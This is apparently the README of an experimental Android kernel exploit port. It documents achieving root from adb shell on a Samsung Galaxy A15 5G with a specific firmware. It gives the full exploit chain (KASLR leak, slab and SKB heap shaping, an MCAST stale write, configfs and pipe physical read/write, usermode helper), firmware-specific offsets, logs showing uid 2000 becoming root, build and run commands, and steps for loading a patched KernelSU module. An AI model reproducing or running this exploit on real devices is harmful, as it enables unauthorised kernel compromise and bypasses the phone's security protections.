# Galaxy A15 5G SM-A156E / A156EDXSAEZG1 experimental port

## Status

Hardware root achieved from `adb shell` on real `SM-A156E` hardware running
`A156EDXSAEZG1` (One UI 8 / Android 16, kernel
`5.15.189-android13-8-33641424`). The exact chain was:

```text
adb shell
-> tracefs KASLR slide
-> controlled 32-object mm_struct slab
-> SKB head shaping
-> order-3 SKB reclaim
-> MCAST stale waiter write (offset 0x78)
-> fake ashmem fops
-> configfs arbitrary read/write
-> pipe physical read/write
-> workqueue usermode helper
-> uid 0 root daemon
```

This is a shell-only experimental profile. It is not in
`support/targets-v3.json` and direct app-domain execution is not validated.
The device has a locked bootloader (One UI 8 removed OEM unlock and the
rollback-protection bit blocks downgrading), so root is per-boot.

## Exact target

| Field | Value |
| --- | --- |
| Model | `SM-A156E` Galaxy A15 5G |
| Firmware | `A156EDXSAEZG1` |
| Kernel | `5.15.189-android13-8-33641424` |
| SoC | MediaTek MT6835 (Dimensity 6300) |
| Payload profile | `a15x-A156EDXSAEZG1` |
| Proven writer | MCAST (`SLIDE_STACK_WRITER=1`) |
| Proven execution domain | `uid=2000`, `u:r:shell:s0` |

The profile is exact-firmware bound. Do not use it on a nearby A156E build or
another A15 model.

## Offset derivation

Every address was re-derived from the stock raw `Image` extracted from the
`AP_A156EDXSAEZG1` firmware (`sha256 554de44bdf9c46f1...`):

- symbols recovered with `vmlinux-to-elf` (base `ffffffc008000000`);
- struct layouts read from the same kernel's BTF;
- `.data` anchors read back out of the raw image:
  - `ashmem_misc+0x10 == ashmem_fops == 0x1ec7aa0`;
  - `random_table[4].data == "boot_id"`;
  - `nfulnl_logger.name == "nfnetlink_log"` at `0x1c54dcc`;
- `P0` candidates are 64 x `0x8000` with probe `0x1f8000`;
- `P0_KERNEL_PHYS_LOAD 0x40000000` follows the MediaTek A15 5.10 target and
  this device's `vendor_boot` kernel_addr; the LK load address was not
  disassembled.

`MCAST_WAITER_OFF 0x78`, `SKB_*` and the struct offsets are inherited from the
5.15 Samsung sibling profile and were hardware-confirmed here.

### `MM_STRUCT_SZ` pitfall

BTF reports `sizeof(struct mm_struct) = 0x3e0`, but `mm_cachep` is created
with `SLAB_HWCACHE_ALIGN`, so the slab object size is rounded to the 64-byte
cache line: **`0x400`**, i.e. 32 objects per order-3 page. KernelSnitch
bruteforce strides and `controlled_mm_valid` must use the slab object size,
not raw `sizeof`. With `0x3e0` the scan could only match the single
coincidental offset `0x7c00` and failed after 256 scans; with `0x400` the
controlled group filled to 32/32 in seconds and the exploit completed on
attempt 1.

## Hardware validation

```text
slide tracefs caller=ffffffc00810db0c candidate=00000000
slide-kaslr-ok source=tracefs base=ffffffc008000000 slide=0000000000000000
controlled mm group full group=4 base=ffffff80fffa0000 attempts=44 zone=normal
kernel page prepare mode=0 attempt=1/2 elapsed_ms=60585 base=ffffff80fffa0000
slide pi stage=writer-enter tid=8193
slide mcast returned domain=10 level=41 option=46 offset=0x78 ret=-1 errno=99 calls=1 sched_ok=1
slide pi stage=writer-return tid=8193 sched_ok=1 window=1
cfi write ret=35 errno=0
phys step pipe probe found=1 pipebuf=ffffff806c540000 idx=210
phys step probed write done ok=1
root umh result wake=1 complete=1 retval=0 socket=1
pipe physrw done=1 root=1 kaslr=1 read_ok=1 write_ok=1 rw64=1/1 uid=2000->0
exploit completed attempt=1/4
```

Temporary root:

```sh
$ adb shell "/data/local/tmp/cve-2026-43499-root -c id"
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
```

Verified boot remains `green`, warranty bit `0`; the exploit is memory-only.

## Build and run

```sh
make TARGET=a15x-A156EDXSAEZG1 \
  ANDROID_NDK_HOME=$HOME/Library/Android/sdk/ndk/27.2.12479018 all

adb push build/a15x-A156EDXSAEZG1/cve-2026-43499-app.so /data/local/tmp/
adb push build/a15x-A156EDXSAEZG1/cve-2026-43499-root /data/local/tmp/
adb shell 'chmod 755 /data/local/tmp/cve-2026-43499-app.so /data/local/tmp/cve-2026-43499-root'
adb shell "CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root \
  LD_PRELOAD=/data/local/tmp/cve-2026-43499-app.so /system/bin/sleep 3600"
```

Use the app (MCAST) payload, not the legacy pselect preload: the pselect route
reached `writer-enter` and rebooted the kernel on this device.

## KernelSU late-load note

No exact A156E KernelSU module has been built from Samsung OSS source yet. The
prebuilt `android13-5.15.189_kernelsu-gts9-X710XXS6EZF1.ko` module was used
for hardware validation after:

1. patching its `.modinfo` vermagic to
   `5.15.189-android13-8-33641424 SMP preempt mod_unload modversions aarch64`;
2. rebuilding `ksud` with the patched module embedded as
   `android13-5.15_kernelsu.ko`;
3. running the root helper's `--late-load` path with `--allow-shell`.

Audit against the recovered `vmlinux.elf`: 200 undefined symbols, 0 missing
from the target symbol table, 0 CRC mismatches, empty `__versions` section
(manual relocation). KernelSU Manager reports `Working <LKM> [Jailbreak mode]`,
version `32525-2`, and `su` returns `uid=0` in `u:r:ksu:s0` under enforcing.

KernelSU is per-boot; after a reboot the exploit and late-load must be re-run.
The prebuilt module is an interim validation vehicle, not a claim that the
X710 build is exact-source for A156E.

## Scope

Verified only for `SM-A156E` / `A156EDXSAEZG1`. The exploit itself is generic
to the 5.15.189 Samsung family profile but every address in `target.h` is
firmware-specific.
